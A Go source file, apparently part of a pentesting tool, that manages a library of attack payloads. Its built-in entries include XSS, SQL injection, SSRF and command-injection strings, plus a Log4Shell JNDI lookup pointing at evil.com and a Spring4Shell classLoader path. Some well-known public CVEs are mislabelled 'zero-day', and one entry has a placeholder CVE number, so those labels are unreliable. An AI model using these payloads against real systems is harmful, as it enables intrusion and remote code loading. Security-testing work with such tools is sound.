package payloads

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"sync"
	"time"
)

// PayloadLibrary gestiona la biblioteca de payloads
type PayloadLibrary struct {
	payloads   map[string]Payload
	categories map[string][]string
	mux        sync.RWMutex
	cacheDir   string
	enabled    bool
}

// Payload representa un payload de pentesting
type Payload struct {
	ID          string            `json:"id"`
	Name        string            `json:"name"`
	Category    string            `json:"category"`
	Description string            `json:"description"`
	Template    string            `json:"template"`
	Severity    string            `json:"severity"`
	ZeroDay     bool              `json:"zero_day"`
	References  []string          `json:"references"`
	Parameters  map[string]string `json:"parameters"`
	CreatedAt   time.Time         `json:"created_at"`
	UpdatedAt   time.Time         `json:"updated_at"`
}

// Category representa una categoría de payloads
type Category struct {
	Name        string   `json:"name"`
	Description string   `json:"description"`
	PayloadIDs  []string `json:"payload_ids"`
}

// NewPayloadLibrary crea una nueva biblioteca de payloads
func NewPayloadLibrary() *PayloadLibrary {
	home, _ := os.UserHomeDir()
	cacheDir := filepath.Join(home, ".ghostcli", "payloads")
	os.MkdirAll(cacheDir, 0700)

	lib := &PayloadLibrary{
		payloads:   make(map[string]Payload),
		categories: make(map[string][]string),
		cacheDir:   cacheDir,
		enabled:    true, // Gratis en Community Edition
	}

	// Cargar payloads predefinidos
	lib.loadDefaultPayloads()

	// Cargar cache si existe
	lib.loadFromCache()

	return lib
}

// SetEnabled activa/desactiva la biblioteca de payloads
func (l *PayloadLibrary) SetEnabled(enabled bool) {
	l.mux.Lock()
	defer l.mux.Unlock()
	l.enabled = enabled
}

// IsEnabled devuelve si la biblioteca está activa
func (l *PayloadLibrary) IsEnabled() bool {
	l.mux.RLock()
	defer l.mux.RUnlock()
	return l.enabled
}

// GetPayload obtiene un payload por ID
func (l *PayloadLibrary) GetPayload(id string) (*Payload, error) {
	l.mux.RLock()
	defer l.mux.RUnlock()

	if !l.enabled {
		return nil, fmt.Errorf("la biblioteca de payloads está deshabilitada")
	}

	payload, exists := l.payloads[id]
	if !exists {
		return nil, fmt.Errorf("payload no encontrado: %s", id)
	}

	return &payload, nil
}

// GetPayloadsByCategory obtiene payloads por categoría
func (l *PayloadLibrary) GetPayloadsByCategory(category string) ([]Payload, error) {
	l.mux.RLock()
	defer l.mux.RUnlock()

	if !l.enabled {
		return nil, fmt.Errorf("la biblioteca de payloads está deshabilitada")
	}

	ids, exists := l.categories[category]
	if !exists {
		return nil, fmt.Errorf("categoría no encontrada: %s", category)
	}

	var payloads []Payload
	for _, id := range ids {
		if payload, exists := l.payloads[id]; exists {
			payloads = append(payloads, payload)
		}
	}

	return payloads, nil
}

// GetZeroDayPayloads obtiene payloads zero-day
func (l *PayloadLibrary) GetZeroDayPayloads() ([]Payload, error) {
	l.mux.RLock()
	defer l.mux.RUnlock()

	if !l.enabled {
		return nil, fmt.Errorf("la biblioteca de payloads está deshabilitada")
	}

	var zeroDay []Payload
	for _, payload := range l.payloads {
		if payload.ZeroDay {
			zeroDay = append(zeroDay, payload)
		}
	}

	return zeroDay, nil
}

// SearchPayloads busca payloads por keyword
func (l *PayloadLibrary) SearchPayloads(keyword string) ([]Payload, error) {
	l.mux.RLock()
	defer l.mux.RUnlock()

	if !l.enabled {
		return nil, fmt.Errorf("la biblioteca de payloads está deshabilitada")
	}

	var results []Payload
	for _, payload := range l.payloads {
		if containsKeyword(payload.Name, keyword) ||
			containsKeyword(payload.Description, keyword) ||
			containsKeyword(payload.Category, keyword) {
			results = append(results, payload)
		}
	}

	return results, nil
}

// AddPayload añade un nuevo payload a la biblioteca
func (l *PayloadLibrary) AddPayload(payload Payload) error {
	l.mux.Lock()
	defer l.mux.Unlock()

	if !l.enabled {
		return fmt.Errorf("la biblioteca de payloads está deshabilitada")
	}

	payload.ID = generateID(payload.Name)
	payload.CreatedAt = time.Now()
	payload.UpdatedAt = time.Now()

	l.payloads[payload.ID] = payload

	// Añadir a categoría
	l.categories[payload.Category] = append(l.categories[payload.Category], payload.ID)

	return l.saveToCache()
}

// UpdatePayload actualiza un payload existente
func (l *PayloadLibrary) UpdatePayload(id string, updates map[string]any) error {
	l.mux.Lock()
	defer l.mux.Unlock()

	if !l.enabled {
		return fmt.Errorf("la biblioteca de payloads está deshabilitada")
	}

	payload, exists := l.payloads[id]
	if !exists {
		return fmt.Errorf("payload no encontrado: %s", id)
	}

	// Aplicar actualizaciones
	if name, ok := updates["name"].(string); ok {
		payload.Name = name
	}
	if description, ok := updates["description"].(string); ok {
		payload.Description = description
	}
	if template, ok := updates["template"].(string); ok {
		payload.Template = template
	}
	if severity, ok := updates["severity"].(string); ok {
		payload.Severity = severity
	}
	if zeroDay, ok := updates["zero_day"].(bool); ok {
		payload.ZeroDay = zeroDay
	}

	payload.UpdatedAt = time.Now()
	l.payloads[id] = payload

	return l.saveToCache()
}

// DeletePayload elimina un payload
func (l *PayloadLibrary) DeletePayload(id string) error {
	l.mux.Lock()
	defer l.mux.Unlock()

	if !l.enabled {
		return fmt.Errorf("la biblioteca de payloads está deshabilitada")
	}

	payload, exists := l.payloads[id]
	if !exists {
		return fmt.Errorf("payload no encontrado: %s", id)
	}

	// Eliminar de categoría
	var newIDs []string
	for _, catID := range l.categories[payload.Category] {
		if catID != id {
			newIDs = append(newIDs, catID)
		}
	}
	l.categories[payload.Category] = newIDs

	delete(l.payloads, id)

	return l.saveToCache()
}

// GetCategories devuelve todas las categorías
func (l *PayloadLibrary) GetCategories() []string {
	l.mux.RLock()
	defer l.mux.RUnlock()

	var cats []string
	for cat := range l.categories {
		cats = append(cats, cat)
	}

	return cats
}

// loadDefaultPayloads carga los payloads predefinidos
func (l *PayloadLibrary) loadDefaultPayloads() {
	// XSS Payloads
	l.addPayload(Payload{
		Name:        "XSS - Reflected Basic",
		Category:    "xss",
		Description: "XSS reflejado básico para probar inyección de scripts",
		Template:    "<script>alert('XSS')</script>",
		Severity:    "medium",
		ZeroDay:     false,
		Parameters: map[string]string{
			"vector": "reflection",
		},
	})

	l.addPayload(Payload{
		Name:        "XSS - Stored DOM",
		Category:    "xss",
		Description: "XSS almacenado vía manipulación DOM",
		Template:    "<img src=x onerror=alert('DOM XSS')>",
		Severity:    "high",
		ZeroDay:     false,
		Parameters: map[string]string{
			"vector": "dom",
		},
	})

	// SQL Injection Payloads
	l.addPayload(Payload{
		Name:        "SQLi - Union Based",
		Category:    "sqli",
		Description: "Inyección SQL basada en UNION",
		Template:    "' UNION SELECT 1,2,3,4--",
		Severity:    "high",
		ZeroDay:     false,
		Parameters: map[string]string{
			"vector": "union",
		},
	})

	l.addPayload(Payload{
		Name:        "SQLi - Time Based Blind",
		Category:    "sqli",
		Description: "Inyección SQL ciega basada en tiempo",
		Template:    "' AND SLEEP(5)--",
		Severity:    "high",
		ZeroDay:     false,
		Parameters: map[string]string{
			"vector": "blind_time",
		},
	})

	// SSRF Payloads
	l.addPayload(Payload{
		Name:        "SSRF - Internal Port Scan",
		Category:    "ssrf",
		Description: "SSRF para escaneo de puertos internos",
		Template:    "http://127.0.0.1:80",
		Severity:    "critical",
		ZeroDay:     false,
		Parameters: map[string]string{
			"vector": "internal",
		},
	})

	// RCE Payloads
	l.addPayload(Payload{
		Name:        "RCE - Command Injection",
		Category:    "rce",
		Description: "Inyección de comandos básica",
		Template:    "; whoami",
		Severity:    "critical",
		ZeroDay:     false,
		Parameters: map[string]string{
			"vector": "command",
		},
	})

	// Payloads avanzados
	l.addPayload(Payload{
		Name:        "Zero-Day - Prototype Pollution",
		Category:    "zero_day",
		Description: "Payload de contaminación de prototipo (actualizado 2024)",
		Template:    "__proto__.isAdmin=true",
		Severity:    "critical",
		ZeroDay:     true,
		References: []string{
			"https://github.com/HoLyVieR/prototype-pollution-nsec18",
		},
		Parameters: map[string]string{
			"vector": "prototype_pollution",
			"cve":    "CVE-2024-XXXX",
		},
	})

	l.addPayload(Payload{
		Name:        "Zero-Day - Log4Shell Variant",
		Category:    "zero_day",
		Description: "Variante de Log4Shell para bypass de WAF",
		Template:    "${jndi:ldap://evil.com/a}",
		Severity:    "critical",
		ZeroDay:     true,
		References: []string{
			"https://www.lunasec.io/docs/log4shell/",
		},
		Parameters: map[string]string{
			"vector": "jndi_injection",
			"cve":    "CVE-2021-44228",
		},
	})

	l.addPayload(Payload{
		Name:        "Zero-Day - Spring4Shell Bypass",
		Category:    "zero_day",
		Description: "Bypass de parche para Spring4Shell",
		Template:    "class.module.classLoader.resources.context.parent.pipeline.pattern",
		Severity:    "critical",
		ZeroDay:     true,
		References: []string{
			"https://spring.io/blog/2022/03/31/spring-framework-rce-announcements",
		},
		Parameters: map[string]string{
			"vector": "property_binding",
			"cve":    "CVE-2022-22965",
		},
	})
}

// addPayload añade un payload sin locks (uso interno)
func (l *PayloadLibrary) addPayload(payload Payload) {
	payload.ID = generateID(payload.Name)
	payload.CreatedAt = time.Now()
	payload.UpdatedAt = time.Now()
	l.payloads[payload.ID] = payload
	l.categories[payload.Category] = append(l.categories[payload.Category], payload.ID)
}

// saveToCache guarda la biblioteca en disco
func (l *PayloadLibrary) saveToCache() error {
	data, err := json.Marshal(l.payloads)
	if err != nil {
		return err
	}

	cachePath := filepath.Join(l.cacheDir, "payloads.json")
	return os.WriteFile(cachePath, data, 0600)
}

// loadFromCache carga la biblioteca desde disco
func (l *PayloadLibrary) loadFromCache() error {
	cachePath := filepath.Join(l.cacheDir, "payloads.json")
	data, err := os.ReadFile(cachePath)
	if err != nil {
		return nil // No es crítico si no existe
	}

	var payloads map[string]Payload
	if err := json.Unmarshal(data, &payloads); err != nil {
		return err
	}

	l.payloads = payloads

	// Reconstruir categorías
	l.categories = make(map[string][]string)
	for _, payload := range payloads {
		l.categories[payload.Category] = append(l.categories[payload.Category], payload.ID)
	}

	return nil
}

// containsKeyword verifica si un texto contiene un keyword
func containsKeyword(text, keyword string) bool {
	return len(text) > 0 && len(keyword) > 0 &&
		contains(text, keyword)
}

// contains verifica si un string contiene otro (case-insensitive)
func contains(s, substr string) bool {
	s = toLower(s)
	substr = toLower(substr)
	return len(s) >= len(substr) &&
		(s == substr || findSubstring(s, substr))
}

// toLower convierte un string a minúsculas
func toLower(s string) string {
	result := make([]byte, len(s))
	for i := 0; i < len(s); i++ {
		c := s[i]
		if c >= 'A' && c <= 'Z' {
			result[i] = c + 32
		} else {
			result[i] = c
		}
	}
	return string(result)
}

// findSubstring busca un substring en un string
func findSubstring(s, substr string) bool {
	for i := 0; i <= len(s)-len(substr); i++ {
		match := true
		for j := 0; j < len(substr); j++ {
			if s[i+j] != substr[j] {
				match = false
				break
			}
		}
		if match {
			return true
		}
	}
	return false
}

// generateID genera un ID único para un payload
func generateID(name string) string {
	// Hash simple del nombre
	hash := 0
	for i := 0; i < len(name); i++ {
		hash = (hash*31 + int(name[i])) % 1000000
	}
	return fmt.Sprintf("payload_%d", hash)
}
